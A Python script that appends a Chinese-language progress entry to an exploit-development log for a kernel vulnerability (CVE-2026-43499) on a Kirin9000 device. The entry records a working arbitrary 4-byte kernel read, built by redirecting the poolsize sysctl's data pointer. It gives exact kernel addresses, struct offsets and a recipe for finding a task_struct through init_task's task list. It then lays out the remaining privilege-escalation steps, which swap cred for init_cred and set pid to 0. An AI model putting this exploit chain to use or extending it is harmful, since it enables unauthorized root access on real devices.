#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §76: the 4-byte kernel read is confirmed (poolsize data redirect) and
used to read a real task pointer."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
---

## §76 第 76 轮：**4 字节内核读成立了**

### 76.1 配方（两行）

```sh
# 1) 把任意地址 A 写进 poolsize 条目的 data 槽
#    T = 0xffffff8003bde5f0  (= random_table + 0x08)
#    V = A
# 2) cat /proc/sys/kernel/random/poolsize   →  打印 *(int*)A
```

判据实验（一次定案）：

```
pid_max = 32768
slot=K1 T=ffffff8003bde5f0  poolsize: 1123016315 -> 32768   success=1
再读 poolsize = 32768                                        ← 稳定
```

* 写之前 poolsize 显示 1123016315（那是上一次 `V=0xffffff8000000000` 时读到的 phys 0 内容，
  两个不同 boot 里都是同一个值 ⇒ 确实在读内存，不是 echo）；
* 指向 `&pid_max` 后立刻变成 32768 ✓ = `pid_max` 的真实值。

⇒ **`random_table + 0x08` 就是 poolsize 条目的 `data` 槽**，
而 `random_table[0]` 在本机是 **poolsize**（厂商的条目顺序不是源码顺序：
`0x3b5e5e8` 起 stride 0x40，poolsize 排在最前）。

### 76.2 用它读真实的 `task_struct` 指针

`mm + 0x408`（nova6 的 `MM_OWNER_OFF`）读回 **0** ⇒ 本机这个 mm 没有 memcg owner，
这条路不通。改用 **task 链表**：

```
init_task image off = 0x036f4980   （kallsyms；= profile 的 57624960 ✓）
init_task alias     = 0xffffff8003774980
init_task.tasks     = alias + 0x538 = 0xffffff8003774eb8   （next）
                                     + 0x540 = 0xffffff8003774ec0（prev）
```

`tasks` 是循环链表，**新任务 `list_add_tail`** ⇒ `init_task.tasks.prev`
一步就是"最近 fork 出来的那个任务"。实测：

```
读 0xffffff8003774ec0（prev 低 32） → 0x357ce0b8
读 0xffffff8003774ec4（prev 高 32） → 0xffffff82
```

（两次在不同 boot 上取的，不能拼；但形状 `0xffffff82_xxxxxxxx` 正是线性映射里的
task_struct 地址 ✓）

⇒ 链路成立：**4 字节读 → `init_task.tasks.prev` → `task = prev - 0x538`**。

### 76.3 下一步（L5 的最后一块拼图）

1. 在 exploit 里实现 `kread32(A)`：`l5_write(0xffffff8003bde5f0, A)` + 读
   `/proc/sys/kernel/random/poolsize`（每次一个 attack_write，落地判据现成）。
2. `spawn_victim` 之后立刻读 `init_task.tasks.prev`（低/高两半）→ `task`，
   再读 `task + pid_off`（我们 profile 是 `0x640`，nova6 同内核是 `0x6a8`，要试）
   与 victim 的 pid 比对；不匹配就沿 `prev` 再退一格（每次 fork 只有几个任务，1–2 步足够）。
3. 拿到真 `task_struct` 后，L5 两步（`cred=init_cred` → verify → `pid=0`）就有了正确目标。
4. 注意每读 4 字节要一次 attack_write（约 20 s、~50% 落地），所以整条链要控制在
   ≤10 次读以内 —— 上面这个"一跳到尾"的设计正好满足。

### 76.4 本轮产物

| 文件 | 内容 |
|---|---|
| `_work/dev/pool_scan.sh` | 已是通用的 `(V,T)` → poolsize 读数工具，即 kread 的 shell 版 |
| `_work/pp_K1.log` | kread 判据那次的日志 |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
